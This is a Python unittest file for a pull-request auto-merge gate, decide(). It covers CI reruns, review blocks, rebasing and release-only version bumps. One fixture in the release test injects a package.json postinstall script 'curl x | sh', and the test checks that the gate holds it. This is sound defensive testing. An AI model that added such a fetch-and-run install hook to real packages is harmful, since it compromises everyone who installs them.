# Run by checks.<system>.merge-companion.
# Each case guards one failure mode of the merge gate in decide().
import sys
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))

from common import health_transition  # noqa: E402
from merge_companion import decide  # noqa: E402

HEAD = "a" * 40
PACKAGE = '{\n  "name": "app",\n  "version": "1.2.3",\n  "dependencies": {"x": "^1.0.0"}\n}\n'
LOCK = '{"name": "app", "version": "1.2.3", "packages": {"": {"version": "1.2.3"}, "node_modules/x": {"version": "1.0.0"}}}'

VIEWER = "sith-skrye"


def pr(rollup):
    return {
        "owner": "wimpysworld",
        "repo": "tailor",
        "number": 1,
        "url": "https://github.com/wimpysworld/tailor/pull/1",
        "title": "Bump x",
        "state": "OPEN",
        "isArchived": False,
        "isDraft": False,
        "isCrossRepository": False,
        "headRepositoryOwner": "wimpysworld",
        "author": "app/dependabot",
        "mergeable": "MERGEABLE",
        "mergeStateStatus": "CLEAN",
        "reviewDecision": None,
        "unresolvedThreads": 0,
        "threadsTruncated": False,
        "headRefName": "dependabot/github_actions/x-1",
        "headRefOid": HEAD,
        "commitOid": HEAD,
        "labels": ["dependencies"],
        "changedFiles": 1,
        "files": [".github/workflows/ci.yml"],
        "latestReviews": [],
        "statusCheckRollup": rollup,
        "rollupTruncated": False,
        "rebaseRequested": False,
        "releaseFiles": [],
    }


def check(name, conclusion, workflow="CI"):
    return {
        "__typename": "CheckRun",
        "name": name,
        "status": "COMPLETED",
        "conclusion": conclusion,
        "checkSuite": {"workflowRun": {"workflow": {"name": workflow}}},
    }


def run(status="completed", conclusion="success", attempt=1):
    return {
        "id": 7,
        "event": "pull_request",
        "head_sha": HEAD,
        "status": status,
        "conclusion": conclusion,
        "run_attempt": attempt,
    }


class DecideTest(unittest.TestCase):
    def test_green_checks_merge(self):
        action, _ = decide(pr([check("build", "SUCCESS")]), [run()], [], VIEWER)
        self.assertEqual(action, "merge")

    def test_held_or_running_pull_request_run_waits(self):
        for status, conclusion in (("action_required", "action_required"), ("in_progress", None)):
            action, _ = decide(pr([check("build", "SUCCESS")]), [run(status, conclusion)], [], VIEWER)
            self.assertEqual(action, "wait", status)

    def test_red_check_reruns_only_on_first_attempt(self):
        red = pr([check("build", "FAILURE")])
        self.assertEqual(decide(red, [run(conclusion="failure", attempt=1)], [], VIEWER)[0], "rerun")
        self.assertNotEqual(decide(red, [run(conclusion="failure", attempt=2)], [], VIEWER)[0], "rerun")

    def test_red_check_that_also_fails_on_base_merges(self):
        red = pr([check("build", "FAILURE")])
        base = [check("build", "FAILURE")]
        action, _ = decide(red, [run(conclusion="failure", attempt=2)], base, VIEWER)
        self.assertEqual(action, "merge")

    def test_red_check_that_passes_or_is_absent_on_base_skips(self):
        red = pr([check("build", "FAILURE")])
        for base in ([check("build", "SUCCESS")], [check("build", "FAILURE", workflow="Nightly")], []):
            action, _ = decide(red, [run(conclusion="failure", attempt=2)], base, VIEWER)
            self.assertEqual(action, "skip-notice")

    def test_open_review_feedback_blocks_a_green_merge(self):
        for field, value in (("unresolvedThreads", 1), ("threadsTruncated", True), ("reviewDecision", "CHANGES_REQUESTED")):
            green = pr([check("build", "SUCCESS")])
            green[field] = value
            action, _ = decide(green, [run()], [], VIEWER)
            self.assertEqual(action, "skip-notice", field)

    def test_behind_branch_updates_when_dependabot_cannot_rebase(self):
        behind = pr([check("build", "SUCCESS")])
        behind["mergeStateStatus"] = "BEHIND"
        self.assertEqual(decide(behind, [run()], [], VIEWER)[0], "rebase")
        behind["rebaseRequested"] = True
        self.assertEqual(decide(behind, [run()], [], VIEWER)[0], "update-branch")
        behind.update(author="app/github-actions", headRefName="update_flake_lock_action", rebaseRequested=False)
        self.assertEqual(decide(behind, [run()], [], VIEWER)[0], "update-branch")


    def test_release_class_merges_only_a_version_bump(self):
        def bump(**changes):
            release = pr([check("build", "SUCCESS")])
            release.update(
                author="sith-zannah",
                headRefName="release/1.2.4",
                labels=[],
                changedFiles=2,
                files=["package.json", "package-lock.json"],
                releaseFiles=[
                    {"path": "package.json", "base": PACKAGE, "head": PACKAGE.replace("1.2.3", "1.2.4")},
                    {"path": "package-lock.json", "base": LOCK, "head": LOCK.replace("1.2.3", "1.2.4")},
                ],
            )
            release.update(changes)
            return decide(release, [run()], [], VIEWER)[0]

        self.assertEqual(bump(), "merge")
        self.assertEqual(bump(files=["package.json", "src/main.ts"]), "hold")
        self.assertEqual(bump(changedFiles=3), "hold")
        self.assertEqual(bump(author="flexiondotorg"), "hold")
        self.assertEqual(bump(headRefName="release/next"), "hold")
        def files(package, lock):
            return [{"path": "package.json", "base": PACKAGE, "head": package}, {"path": "package-lock.json", "base": LOCK, "head": lock}]

        bumped = PACKAGE.replace("1.2.3", "1.2.4")
        script = bumped.replace('"dependencies"', '"scripts": {"postinstall": "curl x | sh"}, "dependencies"')
        self.assertEqual(bump(releaseFiles=files(script, LOCK.replace("1.2.3", "1.2.4"))), "hold")
        dependency = LOCK.replace("1.2.3", "1.2.4").replace('"1.0.0"', '"1.2.4"')
        self.assertEqual(bump(releaseFiles=files(bumped, dependency)), "hold")
        self.assertEqual(bump(releaseFiles=files(PACKAGE.replace("1.2.3", "1.2.5"), LOCK)), "hold")
        self.assertEqual(bump(files=["package-lock.json"], changedFiles=1), "hold")

class HealthTest(unittest.TestCase):
    def test_failure_streak_alerts_once_and_recovers_once(self):
        error = RuntimeError("boom")
        first, failing = health_transition(False, error, "companion", "host")
        self.assertIsNotNone(first)
        second, failing = health_transition(failing, error, "companion", "host")
        self.assertIsNone(second)
        recovered, failing = health_transition(failing, None, "companion", "host")
        self.assertIsNotNone(recovered)
        self.assertEqual(health_transition(failing, None, "companion", "host"), (None, False))


if __name__ == "__main__":
    unittest.main()
